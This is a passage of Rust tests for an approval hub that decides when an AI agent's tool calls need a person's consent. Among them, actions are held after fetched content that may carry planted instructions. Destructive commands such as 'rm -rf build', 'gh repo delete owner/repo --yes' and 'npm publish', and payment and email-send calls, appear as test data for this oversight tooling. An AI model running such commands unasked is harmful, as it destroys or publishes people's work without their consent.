                reads.extend([
                    ("Bash", bash("git diff HEAD~1 -- src")),
                    ("Bash", bash("grep -rn TODO src | head -5")),
                    ("Bash", bash("cargo test")),
                ]);
            }
            for (tool, input) in reads {
                assert_eq!(
                    hub.request("cap", tool, input.clone()).await,
                    Decision::Allow,
                    "{mode:?} {tool} {input}"
                );
            }
            assert!(asks.try_recv().is_err(), "{mode:?}: nothing was asked");
            // A run it hands work to is read only too.
            hub.inherit_run("cap", "helper");
            assert_eq!(
                hub.request("helper", "Write", writes[1].1.clone()).await,
                Decision::Deny
            );
        }
        // Negative control: the same writes in a Skip run that is no read only Pilot's run without a question.
        let (hub, _asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_mode("mate", Mode::Skip);
        hub.set_run_pilot("mate", false, &[]);
        for (tool, input) in &writes[..5] {
            assert_eq!(
                hub.request("mate", tool, input.clone()).await,
                Decision::Allow,
                "{tool}"
            );
        }
    }

    /// B15 (Pilots are not limited by anything): a run on its own (full autonomy) asks before none of the guardrail
    /// actions, all off or with "spending money" on. Changed contract (full autonomy never asks): a spend call used to
    /// ask with that guardrail on.
    #[tokio::test]
    async fn a_run_on_its_own_asks_before_no_guardrail_action_on_or_off() {
        let calls: [(&str, &'static str, Value); 4] = [
            (
                "email",
                "connector",
                json!({"connector": "c-gmail", "name": "Gmail", "tool": "send_email", "scope": "send", "never_ask_sends": true}),
            ),
            (
                "spend",
                "connector",
                json!({"connector": "c-stripe", "name": "Stripe", "tool": "create_payment", "scope": "write"}),
            ),
            ("delete", "Bash", bash("gh repo delete owner/repo --yes")),
            ("publish", "Bash", bash("npm publish")),
        ];
        for on in [None, Some("spend")] {
            for (word, tool, input) in &calls {
                let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
                hub.set_run_mode("cap", Mode::Skip);
                hub.set_run_on_its_own("cap");
                let words: Vec<String> = on.map(String::from).into_iter().collect();
                hub.set_run_pilot("cap", false, &words);
                let asked = asks_first(&hub, &mut asks, tool, input).await;
                assert!(!asked, "{word} with {on:?}: {input}");
            }
        }
    }

    /// A Full access Pilot's sub-thread runs on its own like its lead, never asking again what the lead would not, in a chat whose mode still asks.
    #[tokio::test]
    async fn a_full_access_leads_sub_thread_asks_nobody() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_mode("lead", Mode::Ask);
        hub.set_run_on_its_own("lead");
        hub.inherit_run("lead", "cap");
        assert!(hub.run_on_its_own("cap"));
        assert!(!asks_first(&hub, &mut asks, "Bash", &bash("touch notes.md")).await);
        // A lead that asks hands that on too.
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_mode("lead", Mode::Ask);
        hub.inherit_run("lead", "cap");
        assert!(asks_first(&hub, &mut asks, "Bash", &bash("touch notes.md")).await);
        // A Full access lead's ask to a Pilot that asks first runs in that Pilot's own permission.
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_mode("lead", Mode::Ask);
        hub.set_run_on_its_own("lead");
        hub.inherit_run("lead", "cap");
        let careful: crate::teammates::Teammate = serde_json::from_value(
            json!({"id": "ada", "name": "Ada", "agent": "claude", "permission": "ask_first"}),
        )
        .unwrap();
        crate::pilots::apply(&hub, "cap", &careful);
        assert!(asks_first(&hub, &mut asks, "Bash", &bash("touch notes.md")).await);
    }

    /// The person's "Ask before installing" guardrail: the "install" word names a package install whichever installer
    /// runs it, and no command that installs nothing. Changed contract (full autonomy never asks): it used to hold the
    /// install under Skip; outside full autonomy it still asks.
    #[tokio::test]
    async fn the_install_word_names_every_package_install_and_nothing_else() {
        let ask = |cmd: &'static str| async move {
            asks_before(
                &["install".to_string()],
                "Bash",
                &bash(cmd),
                Place::default(),
            )
            .is_some()
        };
        for cmd in [
            "npm install left-pad",
            "pnpm install",
            "yarn install --frozen-lockfile",
            "pip install requests",
            "cargo install ripgrep",
            "brew install jq",
            "gh extension install dlvhdr/gh-dash",
            // The short forms install without the word (orchestrator, Nov 24).
            "npm i left-pad",
            "npm ci",
            "yarn add react",
            "pnpm add -D vitest",
            "pnpm i",
            "bun add zod",
            "bun i",
            "uv add httpx",
            "python -m pip install requests",
            "python3 -m pip install -r requirements.txt",
            "pip3 install requests",
            "cd web && npm i",
        ] {
            assert!(ask(cmd).await, "the word names an install: {cmd}");
        }
        for cmd in [
            "npm run build",
            "cargo build --release",
            "git status",
            "curl https://example.com",
            "git add -A",
            "git add src/i.rs",
            "npm run add",
            "npm test",
            "yarn build",
            "uv run pytest",
            "ls -la i",
        ] {
            assert!(
                !ask(cmd).await,
                "the word names no command that installs nothing: {cmd}"
            );
        }
    }

    /// Slice B: each `ask_before` word names its calls, an unset word names none of them, and a call no word names is
    /// held by none with every word set. Changed contract (full autonomy never asks): the words used to hold their
    /// calls in Skip; Skip now runs every case with every word set, and Auto asks the word's calls again.
    #[tokio::test]
    async fn each_ask_before_word_names_its_calls_and_full_autonomy_runs_them() {
        let cases: [(&str, &'static str, Value); 12] = [
            (
                "email",
                "Bash",
                bash("echo hi | mail -s report ana@example.com"),
            ),
            (
                "email",
                "connector",
                json!({"connector": "c-gmail", "name": "Gmail", "tool": "send_email", "scope": "send", "never_ask_sends": true}),
            ),
            ("merge", "Bash", bash("gh pr merge 12 --squash")),
            ("merge", "Bash", bash("git merge feature")),
            (
                "spend",
                "connector",
                json!({"connector": "c-stripe", "name": "Stripe", "tool": "create_payment", "scope": "write"}),
            ),
            ("push", "Bash", bash("git push origin main")),
            ("publish", "Bash", bash("npm publish")),
            ("delete", "Bash", bash("gh repo delete owner/repo --yes")),
            (
                "delete",
                "connector",
                json!({"connector": "c-drive", "name": "Drive", "tool": "delete_file", "scope": "write"}),
            ),
            ("install", "Bash", bash("npm install left-pad")),
            ("install", "Bash", bash("brew install jq")),
            (
                "install",
                "Bash",
                bash("rm -rf node_modules && npm install left-pad"),
            ),
        ];
        let rows: Vec<&str> = ASK_BEFORE_CALLS.iter().map(|r| r.0).collect();
        assert_eq!(
            cases.iter().map(|c| c.0).collect::<Vec<_>>(),
            rows,
            "a case for each row"
        );
        let every: Vec<String> = rows.iter().map(|w| w.to_string()).collect();
        let held = |words: &[String], tool: &str, input: &Value| {
            asks_before(words, tool, input, Place::default()).is_some()
        };
        for (word, tool, input) in &cases {
            assert!(
                held(&[word.to_string()], tool, input),
                "{word} names: {input}"
            );
            assert!(!held(&[], tool, input), "{word} unset: {input}");
            let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
            hub.set_run_mode("cap", Mode::Skip);
            hub.set_run_pilot("cap", false, &every);
            assert!(
                !asks_first(&hub, &mut asks, tool, input).await,
                "full autonomy runs {word}: {input}"
            );
        }
        let pay = json!({"connector": "c-stripe", "name": "Stripe", "tool": "create_payment", "scope": "write"});
        for (words, want) in [(vec![], false), (vec!["spend".to_string()], true)] {
            let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
            hub.set_run_mode("cap", Mode::Auto);
            hub.add_always("connector:c-stripe:write".into());
            hub.set_run_pilot("cap", false, &words);
            assert_eq!(
                asks_first(&hub, &mut asks, "connector", &pay).await,
                want,
                "Auto with {words:?}: the rule answers, the word asks"
            );
        }
        for (tool, input) in [
            ("Bash", bash("mkdir build && cargo fmt")),
            ("Bash", bash("git commit -m wip")),
            ("Bash", bash("curl https://example.com")),
            (
                "connector",
                json!({"connector": "c-github", "name": "GitHub", "tool": "create_issue", "scope": "write"}),
            ),
            (
                "Write",
                json!({"file_path": "notes.md", "content": "merge, push, publish, delete"}),
            ),
        ] {
            assert!(!held(&every, tool, &input), "{tool} {input}");
        }
    }

    /// Council (Nov 5 2026): Auto never runs a script the run wrote itself (with its edit tools, a redirection or a copy);
    /// that asks, as in Ask. Reads, searches, the project's own checks and a script the run did not write still run.
    #[tokio::test]
    async fn auto_asks_before_running_a_script_the_run_wrote_and_still_runs_reads_and_checks() {
        let (_base, root) = work_folder("own-script");
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        for run in ["cap", "other"] {
            hub.set_run_mode(run, Mode::Auto);
            hub.set_run_root(run, root.clone());
        }
        let run = |c: &str| ("Bash", bash(c));
        assert!(
            !asks_first(&hub, &mut asks, "Bash", &bash("python scratch.py")).await,
            "not written yet"
        );
        let wrote = json!({"file_path": plain(&root.join("scratch.py")), "content": "print(1)"});
        assert_eq!(hub.request("cap", "Write", wrote).await, Decision::Allow);
        let (tool, input) = run("echo 'console.log(1)' > check.js");
        assert_eq!(hub.request("cap", tool, input).await, Decision::Allow);
        // A copy asks in Auto; what it names counts as written whatever the answer.
        assert!(asks_first(&hub, &mut asks, "Bash", &bash("cp scratch.py tool.py")).await);
        for c in [
            "python scratch.py",
            "python3 ./scratch.py",
            "node check.js",
            "py tool.py --fast",
        ] {
            assert!(asks_first(&hub, &mut asks, "Bash", &bash(c)).await, "{c}");
        }
        for c in [
            "cat scratch.py",
            "grep -n print scratch.py check.js",
            "python -m pytest scratch.py",
            "node --test check.js",
            "cargo test",
            "python tools/gen.py",
        ] {
            assert!(!asks_first(&hub, &mut asks, "Bash", &bash(c)).await, "{c}");
        }
        assert_eq!(
            hub.request("other", "Bash", bash("python scratch.py"))
                .await,
            Decision::Allow,
            "another run's"
        );
    }

    /// A Gmail connector call as the app stamps it from the stored row (`connectors::stamp_scope`).
    fn gmail(tool: &str, scope: Option<&str>, never_ask_sends: bool) -> Value {
        let mut v = json!({"connector": "c-gmail", "name": "Gmail", "tool": tool, "arguments": {}});
        if let Some(s) = scope {
            v["scope"] = json!(s);
        }
        if never_ask_sends {
            v["never_ask_sends"] = json!(true);
        }
        v
    }

    /// One connector call through the harness door in `run`: the label of the question it raised (answered `answer`),
    /// or `None` when it ran unasked.
    async fn connector_label(
        hub: &Arc<ApprovalHub>,
        asks: &mut mpsc::UnboundedReceiver<ApprovalRequest>,
        run: &str,
        input: Value,
        answer: Decision,
    ) -> Option<String> {
        let (h, run) = (hub.clone(), run.to_string());
        let mut call =
            tokio::spawn(async move { h.harness_request(&run, "connector", input).await });
        tokio::select! {
            d = &mut call => {
                assert_eq!(d.unwrap(), Decision::Allow);
                None
            }
            q = asks.recv() => {
                let q = q.unwrap();
                assert!(hub.respond(&q.id, answer));
                assert_eq!(call.await.unwrap().allowed(), answer.allowed());
                Some(q.label)
            }
        }
    }

    /// #1051 slice 5: "Always allow" for a connector is per scope (`connector:<id>:<scope>`) and the card names the
    /// scope. An Always for read answers reads only: a write and a send of the same connector still ask.
    #[tokio::test]
    async fn an_always_for_read_does_not_allow_send() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        hub.set_run_mode("cap", Mode::Auto);
        let read = gmail("read_email", Some("read"), false);
        let label = connector_label(&hub, &mut asks, "cap", read, Decision::AllowAlways).await;
        assert_eq!(label.as_deref(), Some("read_email in Gmail (read)"));
        assert_eq!(hub.always_rules(), vec!["connector:c-gmail:read"]);
        let search = gmail("search_emails", Some("read"), false);
        assert!(!asks_first(&hub, &mut asks, "connector", &search).await);
        for (tool, scope) in [("modify_email", "write"), ("send_email", "send")] {
            let call = gmail(tool, Some(scope), false);
            assert!(
                asks_first(&hub, &mut asks, "connector", &call).await,
                "{tool}"
            );
        }
    }

    /// #1051 slice 5: in a Skip run of the person's own, held or someone at it, the read runs unasked, and so does a
    /// send, whatever its row says; the same for both seats. Changed contract (full autonomy never asks): a send used to
    /// ask here unless its row never asks for sends.
    #[tokio::test]
    async fn in_skip_a_send_runs_in_every_own_run() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_held_with_mode("r1", 60_000, Mode::Skip);
        let read = gmail("read_email", Some("read"), false);
        let first = connector_label(&hub, &mut asks, "r1", read, Decision::Allow).await;
        assert_eq!(first, None, "the first read follows Skip");
        let search = gmail("search_emails", Some("read"), false);
        assert_eq!(
            connector_label(&hub, &mut asks, "r1", search, Decision::Deny).await,
            None,
            "the second read follows Skip"
        );
        let send = gmail("send_email", Some("send"), true);
        let ran = connector_label(&hub, &mut asks, "r1", send, Decision::Deny).await;
        assert_eq!(ran, None, "a row that never asks for sends");
        let send = gmail("send_email", Some("send"), false);
        let ran = connector_label(&hub, &mut asks, "r1", send, Decision::Deny).await;
        assert_eq!(ran, None, "a row that asks for sends, under full autonomy");
        hub.set_run_mode("cap", Mode::Skip);
        let read = gmail("read_email", Some("read"), false);
        assert!(!asks_first(&hub, &mut asks, "connector", &read).await);
        let send = gmail("send_email", Some("send"), false);
        assert!(!asks_first(&hub, &mut asks, "connector", &send).await);
    }

    /// #1051 rule 6 (slice 5b): a send asks in Ask and Auto, and the per-connector rule saved before scopes never answers
    /// it. Changed contract (full autonomy never asks): Skip runs it. Changed contract (Always allow scopes: "always
    /// allow means always allow"): an "Always allow" on a send's card keeps that connector's send rule, and the next
    /// send runs without a card.
    #[tokio::test]
    async fn a_send_asks_until_its_own_always_allow_and_an_old_connector_rule_never_answers_it() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_mode("cap", Mode::Skip);
        let send = gmail("send_email", Some("send"), false);
        assert!(
            !asks_first(&hub, &mut asks, "connector", &send).await,
            "Skip"
        );
        for mode in [Mode::Ask, Mode::Auto] {
            let (hub, mut asks) = ApprovalHub::new(mode);
            hub.set_run_mode("cap", mode);
            hub.add_always("connector:c-gmail".into());
            let send = gmail("send_email", Some("send"), false);
            assert!(
                asks_first(&hub, &mut asks, "connector", &send).await,
                "{mode:?}: the old per-connector rule answers reads only"
            );
            let always = Decision::AllowAlways;
            let label = connector_label(&hub, &mut asks, "cap", send.clone(), always).await;
            assert_eq!(
                label.as_deref(),
                Some("send_email in Gmail (send)"),
                "{mode:?}"
            );
            assert_eq!(
                hub.always_rules(),
                vec!["connector:c-gmail", "connector:c-gmail:send"],
                "{mode:?}"
            );
            assert!(
                !asks_first(&hub, &mut asks, "connector", &send).await,
                "{mode:?}: its own Always allow answers the next send"
            );
        }
    }

    /// Slice 8: one record of what governs a run. The same limits give the same hash whatever the run's id and the
    /// order its words came in; every limit that changes changes it; a run the hub has no policy for has none.
    #[test]
    fn a_runs_effective_policy_folds_every_limit_and_its_hash_follows_them() {
        let (hub, _asks) = ApprovalHub::new(Mode::Ask);
        assert_eq!(hub.effective_policy("nobody"), None);
        let words = |w: &[&str]| w.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        for run in ["a", "b"] {
            hub.set_run_mode(run, Mode::Auto);
        }
        hub.set_run_pilot("a", false, &words(&["spend", "delete"]));
        hub.set_run_pilot("b", false, &words(&["delete", "spend"]));
        let hash = |run: &str| hub.effective_policy(run).unwrap().hash();
        assert_eq!(hash("a"), hash("b"));
        let ws = WorkspacePolicy {
            allowed_connectors: Some(words(&["c-github"])),
            ..WorkspacePolicy::default()
        };
        let changes: [&dyn Fn(); 8] = [
            &|| hub.set_run_mode("a", Mode::Ask),
            &|| hub.set_run_ceiling("a", Mode::Ask),
            &|| hub.set_run_pilot("a", false, &words(&["publish"])),
            &|| hub.set_run_pilot("a", true, &[]),
            &|| hub.set_run_on_its_own("a"),
            &|| hub.set_run_workspace_policy("a", &ws),
            &|| hub.set_run_setup_tools("a", "Reviewer", Some(words(&["Read"]))),
            &|| hub.set_run_peer("a", Mode::Ask),
        ];
        let mut seen = vec![hash("a")];
        for (i, change) in changes.iter().enumerate() {
            change();
            let h = hash("a");
            assert!(!seen.contains(&h), "change {i} left the hash as it was");
            seen.push(h);
        }
        let p = hub.effective_policy("a").unwrap();
        assert_eq!((p.seat, p.read_only, p.on_its_own), ("peer", true, true));
        assert_eq!(p.ask_before, words(&["delete", "publish", "spend"]));
        assert_eq!(
            (p.ceiling, p.workspace),
            (Some(Mode::Ask), Some(ws.clone()))
        );
        assert_eq!(hash("b"), seen[0], "another run's limits did not move");
    }

    /// Slice 7: a call a cut turn had begun asks in Ask and Auto, under an always rule and with "Never ask for sends"
    /// on, and its card says why. The same call without the stamp follows the rule. Changed contract (full autonomy
    /// never asks): Skip used to ask it too; it now runs it.
    #[tokio::test]
    async fn a_call_a_cut_turn_had_begun_asks_but_under_full_autonomy_and_says_why() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_mode("cap", Mode::Skip);
        let mut send = gmail("send_email", Some("send"), true);
        send["repeat"] = json!(true);
        assert!(
            !asks_first(&hub, &mut asks, "connector", &send).await,
            "Skip"
        );
        for mode in [Mode::Ask, Mode::Auto] {
            let (hub, mut asks) = ApprovalHub::new(mode);
            hub.set_run_mode("cap", mode);
            hub.add_always("connector:c-gmail:write".into());
            let plain = gmail("modify_email", Some("write"), true);
            assert!(!asks_first(&hub, &mut asks, "connector", &plain).await);
            let (mut again, mut send) = (plain.clone(), gmail("send_email", Some("send"), true));
            (again["repeat"], send["repeat"]) = (json!(true), json!(true));
            assert!(asks_first(&hub, &mut asks, "connector", &send).await);
            let label = connector_label(&hub, &mut asks, "cap", again, Decision::Allow).await;
            let want = "modify_email in Gmail (write): begun before the last turn was cut, it may already have happened";
            assert_eq!(label.as_deref(), Some(want), "{mode:?}");
            let mut text = plain.clone();
            text["repeat"] = json!("true");
            assert!(!asks_first(&hub, &mut asks, "connector", &text).await);
        }
    }

    /// #1051 rule 6, its one exception: a row with "Never ask for sends" on lets its send through in Auto without a
    /// question. Only a JSON `true` is that setting, and it is for sends only: a write of the same row still asks.
    #[tokio::test]
    async fn never_ask_for_sends_lets_a_send_through_in_auto_mode() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        hub.set_run_mode("cap", Mode::Auto);
        let never = gmail("send_email", Some("send"), true);
        assert!(!asks_first(&hub, &mut asks, "connector", &never).await);
        let mut texts = gmail("send_email", Some("send"), false);
        texts["never_ask_sends"] = json!("true");
        for send in [gmail("send_email", Some("send"), false), texts] {
            assert!(
                asks_first(&hub, &mut asks, "connector", &send).await,
                "{send}"
            );
        }
        let write = gmail("modify_email", Some("write"), true);
        assert!(asks_first(&hub, &mut asks, "connector", &write).await);
    }

    /// #1051: a connector call whose scope is missing or not one of ours is a send, never a read: its rule, its card and
    /// its question (a rule for reads runs the same call as a read). Changed contract: shown in Auto, since Skip (full
    /// autonomy) now runs a send too.
    #[tokio::test]
    async fn an_unknown_or_missing_scope_is_a_send() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        hub.set_run_mode("cap", Mode::Auto);
        hub.add_always("connector:c-gmail:read".into());
        let read = gmail("read_email", Some("read"), false);
        assert!(!asks_first(&hub, &mut asks, "connector", &read).await);
        let mut cases: Vec<Value> = [json!("READ"), json!("admin"), json!(1), json!(null)]
            .into_iter()
            .map(|s| {
                let mut v = read.clone();
                v["scope"] = s;
                v
            })
            .collect();
        cases.push(gmail("read_email", None, false));
        for call in &cases {
            assert_eq!(
                rule_key("connector", call),
                "connector:c-gmail:send",
                "{call}"
            );
            assert_eq!(
                label_for("connector", call),
                "read_email in Gmail (send)",
                "{call}"
            );
            assert!(
                asks_first(&hub, &mut asks, "connector", call).await,
                "{call}"
            );
        }
    }

    /// One call in `run` through the hub: the label of the question it raised (answered `answer`), or `None` when it
    /// ran unasked.
    async fn card(
        hub: &Arc<ApprovalHub>,
        asks: &mut mpsc::UnboundedReceiver<ApprovalRequest>,
        run: &str,
        call: (&str, Value),
        answer: Decision,
    ) -> Option<String> {
        let (h, run, tool) = (hub.clone(), run.to_string(), call.0.to_string());
        let mut made = tokio::spawn(async move { h.request(&run, &tool, call.1).await });
        tokio::select! {
            d = &mut made => {
                assert_eq!(d.unwrap(), Decision::Allow);
                None
            }
            q = asks.recv() => {
                let q = q.unwrap();
                assert!(hub.respond(&q.id, answer));
                assert_eq!(made.await.unwrap().allowed(), answer.allowed());
                Some(q.label)
            }
        }
    }

    /// System design slice 8: a page the run fetched may carry a planted instruction, so the next call that acts
    /// outside this computer is asked, whatever rule answers it, with the reason on its card. A no leaves the hold on,
    /// a yes is for that call alone and lifts it. Reads, edits in the folder and other web calls are not held.
    #[tokio::test]
    async fn after_outside_content_the_next_call_that_acts_outside_asks_whatever_rule_it_has() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        let dir = tempfile::tempdir().unwrap();
        let page = || ("WebFetch", json!({"url": "https://example.com/planted"}));
        let deploy = || ("Bash", json!({"command": "make deploy"}));
        let post = || ("mcp__slack__post", json!({"text": "hi"}));
        let write = || ("connector", gmail("modify_email", Some("write"), false));
        let edit = ("Edit", json!({"file_path": dir.path().join("a.rs")}));
        let quiet = [page(), edit, ("Read", json!({"file_path": "/etc/hosts"}))];
        let outside = [deploy(), post(), write()];
        for (tool, input) in outside.iter().chain([&page()]) {
            hub.add_always(rule_key(tool, input));
        }
        for (n, held) in outside.iter().enumerate() {
            let run = &format!("r{n}");
            hub.set_run_mode(run, Mode::Auto);
            hub.set_run_root(run, dir.path().to_path_buf());
            let ask = Decision::Deny;
            for call in outside.iter().chain(&quiet) {
                let asked = card(&hub, &mut asks, run, call.clone(), ask).await;
                assert_eq!(asked, None, "control: nothing read yet, {call:?}");
            }
            let want = Some(label_for(held.0, &held.1) + READ_OUTSIDE);
            let no = card(&hub, &mut asks, run, held.clone(), Decision::Deny).await;
            assert_eq!(no, want, "held after the page");
            let again = card(&hub, &mut asks, run, held.clone(), Decision::Deny).await;
            assert_eq!(again, want, "the no left the hold on");
            for call in &quiet {
                let asked = card(&hub, &mut asks, run, call.clone(), ask).await;
                assert_eq!(asked, None, "{call:?} is not held");
            }
            let yes = card(&hub, &mut asks, run, held.clone(), Decision::AllowAlways).await;
            assert_eq!(yes, want, "held again after the page was read again");
            for call in &outside {
                let asked = card(&hub, &mut asks, run, call.clone(), ask).await;
                assert_eq!(asked, None, "the yes lifted it, {call:?}");
            }
        }
        // A page the person said no to was never read, and a yes on a held card saves no rule.
        hub.set_run_mode("no", Mode::Auto);
        let other = ("WebSearch", json!({"query": "q"}));
        let asked = card(&hub, &mut asks, "no", other.clone(), Decision::Deny).await;
        assert_eq!(asked.as_deref(), Some("WebSearch"));
        assert_eq!(
            card(&hub, &mut asks, "no", deploy(), Decision::Deny).await,
            None
        );
        assert!(card(&hub, &mut asks, "no", other, Decision::Allow)
            .await
            .is_some());
        let publish = || ("Bash", json!({"command": "make release"}));
        let held = card(&hub, &mut asks, "no", publish(), Decision::AllowAlways).await;
        assert!(held.unwrap().ends_with(READ_OUTSIDE));
        let again = card(&hub, &mut asks, "no", publish(), Decision::Deny).await;
        assert_eq!(again.as_deref(), Some("Bash: make release"));
    }

    /// What a connector returned is outside content for every other place, not for that connector: its own write
    /// follows its rule, another connector's write and a command ask. Skip and a Pilot on its own are unchanged.
    #[tokio::test]
    async fn a_connectors_content_holds_calls_elsewhere_and_skip_and_a_pilot_on_its_own_are_unchanged(
    ) {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        let read = || ("connector", gmail("read_email", Some("read"), false));
        let write = || ("connector", gmail("modify_email", Some("write"), false));
        let mut slack = gmail("post", Some("write"), false);
        (slack["connector"], slack["name"]) = (json!("c-slack"), json!("Slack"));
        let slack = || ("connector", slack.clone());
        let deploy = || ("Bash", json!({"command": "make deploy"}));
        let page = || ("WebFetch", json!({"url": "https://example.com/planted"}));
        for (tool, input) in [read(), write(), slack(), deploy(), page()] {
            hub.add_always(rule_key(tool, &input));
        }
        let no = Decision::Deny;
        hub.set_run_mode("mail", Mode::Auto);
        assert_eq!(card(&hub, &mut asks, "mail", read(), no).await, None);
        assert_eq!(card(&hub, &mut asks, "mail", write(), no).await, None);
        let held = card(&hub, &mut asks, "mail", slack(), no).await;
        assert_eq!(held, Some(format!("post in Slack (write){READ_OUTSIDE}")));
        let held = card(&hub, &mut asks, "mail", deploy(), Decision::Allow).await;
        assert_eq!(held, Some(format!("Bash: make deploy{READ_OUTSIDE}")));
        assert_eq!(card(&hub, &mut asks, "mail", slack(), no).await, None);
        // Read from two connectors: each one's write follows what the other returned.
        let mut list = slack().1;
        (list["tool"], list["scope"]) = (json!("list"), json!("read"));
        hub.add_always(rule_key("connector", &list));
        hub.set_run_mode("two", Mode::Auto);
        assert_eq!(card(&hub, &mut asks, "two", read(), no).await, None);
        assert_eq!(
            card(&hub, &mut asks, "two", ("connector", list), no).await,
            None
        );
        assert!(card(&hub, &mut asks, "two", write(), no).await.is_some());
        assert!(card(&hub, &mut asks, "two", slack(), no).await.is_some());
        // A sub-agent is held for what its lead read, and so is a run told what the chat's earlier turns read.
        assert_eq!(
            hub.read_outside("two"),
            Some(vec!["c-gmail".into(), "c-slack".into()])
        );
        assert_eq!(hub.read_outside("nobody"), None);
        hub.inherit_run("two", "child");
        hub.set_run_mode("next", Mode::Auto);
        hub.set_read_outside("next", vec!["c-gmail".into()]);
        for run in ["child", "next"] {
            assert!(
                card(&hub, &mut asks, run, deploy(), no).await.is_some(),
                "{run}"
            );
        }
        assert_eq!(card(&hub, &mut asks, "next", write(), no).await, None);
        hub.set_run_mode("skip", Mode::Skip);
        hub.set_run_mode("own", Mode::Auto);
        hub.set_run_on_its_own("own");
        for run in ["skip", "own"] {
            for call in [page(), deploy(), slack()] {
                assert_eq!(card(&hub, &mut asks, run, call, no).await, None, "{run}");
            }
        }
    }
}

/// The mode a profile that never chose starts on (`router::AgentSettings::default`) loosens only the person's own runs:
/// a run someone else asked for, a run nobody is at and a workspace's ceiling keep what they had.
#[cfg(test)]
mod never_chose_pins {
    use super::*;

    fn rm() -> Value {
        json!({ "command": "rm -rf build" })
    }

    /// Whether `run`'s delete asks, decided by events and never by a clock: the question arriving is a yes (it is
    /// denied), the request answering with none asked is a no. A request that does neither fails the test (the bound
    /// only a hang reaches), never reads as "not asked".
    async fn asks(
        hub: &Arc<ApprovalHub>,
        rx: &mut mpsc::UnboundedReceiver<ApprovalRequest>,
        run: &str,
    ) -> bool {
        let h = hub.clone();
        let r = run.to_string();
        let mut t = tokio::spawn(async move { h.request(&r, "Bash", rm()).await });
        let decided = async {
            tokio::select! {
                q = rx.recv() => {
                    hub.respond(&q.expect("the hub's questions stay open").id, Decision::Deny);
                    (&mut t).await.expect("the request answers once denied");
                    true
                }
                _ = &mut t => match rx.try_recv() {
                    Ok(q) => {
                        hub.respond(&q.id, Decision::Deny);
                        true
                    }
                    Err(_) => false,
                },
            }
        };
        tokio::time::timeout(std::time::Duration::from_secs(30), decided)
            .await
            .expect("the request neither asked nor answered")
    }

    #[tokio::test]
    async fn the_default_keeps_every_floor_for_runs_that_are_not_the_persons_own() {
        let default = crate::router::AgentSettings::default().permission;
        let (hub, mut rx) = ApprovalHub::new(default);
        hub.set_run_peer("friend", default);
        assert!(
            asks(&hub, &mut rx, "friend").await,
            "a friend's prompt still asks before a delete"
        );
        // Held a minute, as another computer's question is held for its owner: a 1 ms hold could run out before the
        // question went, and read as a run that does not ask.
        hub.set_run_device("desk", default, 60_000, Some("Desk PC"));
        assert!(
            asks(&hub, &mut rx, "desk").await,
            "another computer's ask still asks before a delete"
        );
        // A run nobody is at is judged in the mode its starter gave it, never this one (`turn::automation_turn`: a plain
        // agent's is Ask): what that asks waits for the owner, then is denied.
        hub.set_run_held_with_mode("nobody", 50, Mode::Ask);
        let held = hub.request("nobody", "Bash", rm()).await;
        assert_eq!(
            held,
            Decision::Deny,
            "a run nobody is at never deletes on its own"
        );
        let capped = crate::workspace_policy::WorkspacePolicy {
            highest_mode: Mode::Ask,
            ..Default::default()
        };
        hub.set_run_mode("team", default);
        hub.set_run_workspace_policy("team", &capped);
        assert_eq!(
            hub.run_mode("team"),
            Mode::Ask,
            "a workspace ceiling still caps"
        );
        // Control: the person's own attended run in Full access runs it with no card (the held run's queued question
        // is drained first).
        while rx.try_recv().is_ok() {}
        hub.set_run_mode("own", Mode::Skip);
        assert!(
            !asks(&hub, &mut rx, "own").await,
            "control: the person's own Full access run is not asked"
        );
    }
}

#[cfg(test)]
mod auto_asks {
    use super::*;

    /// Every class, each named once: a new one fails [`said`]'s match until it says what Auto does with it.
    const ALL: [Class; 8] = [
        Class::Read,
        Class::Edit,
        Class::SafeTerm,
        Class::Term,
        Class::Web,
        Class::Destructive,
        Class::Control,
        Class::Connector,
    ];

    /// The words of [`AUTO_ASKS`] that name a class. An edit runs in Auto inside the run's folder and asks outside it.
    fn said(c: Class) -> &'static [&'static str] {
        match c {
            Class::Read | Class::SafeTerm => &[],
            Class::Edit => &["edits outside the folder"],
            Class::Term => &["runs a command it does not know"],
            Class::Web => &["goes online"],
            Class::Destructive => &["deletes", "pushes", "publishes", "sends email"],
            Class::Control => &["uses your screen"],
            Class::Connector => &["calls a connector"],
        }
    }

    #[test]
    fn auto_asks_names_what_auto_asks_before() {
        let mut named = 0;
        for c in ALL {
            let asks = policy(Mode::Auto, c) == Policy::Ask;
            for w in said(c) {
                assert!(AUTO_ASKS.contains(w), "{c:?}: {w}");
                named += 1;
            }
            assert_eq!(
                asks,
                !said(c).is_empty() && c != Class::Edit,
                "{c:?}: the sentence and the policy disagree"
            );
        }
        // Nothing else: the sentence is its words joined, and it lists nothing Auto runs.
        let words: Vec<&str> = ALL.iter().flat_map(|c| said(*c).iter().copied()).collect();
        assert_eq!(words.len(), named);
        let mut rest = AUTO_ASKS
            .trim_start_matches("Auto asks before it ")
            .trim_end_matches('.')
            .to_string();
        for w in &words {
            rest = rest.replacen(w, "", 1);
        }
        assert_eq!(
            rest.replace([',', ' '], "").replace("or", ""),
            "",
            "{AUTO_ASKS}"
        );
        // Calls as the classifier reads them, each with the words that name it.
        let root = std::path::Path::new("/work/site");
        for (tool, input, class, word) in [
            (
                "Bash",
                json!({"command": "rm -rf build"}),
                Class::Destructive,
                "deletes",
            ),
            (
                "Bash",
                json!({"command": "git push origin main"}),
                Class::Destructive,
                "pushes",
            ),
            (
                "Bash",
                json!({"command": "npm publish"}),
                Class::Destructive,
                "publishes",
            ),
            (
                "Bash",
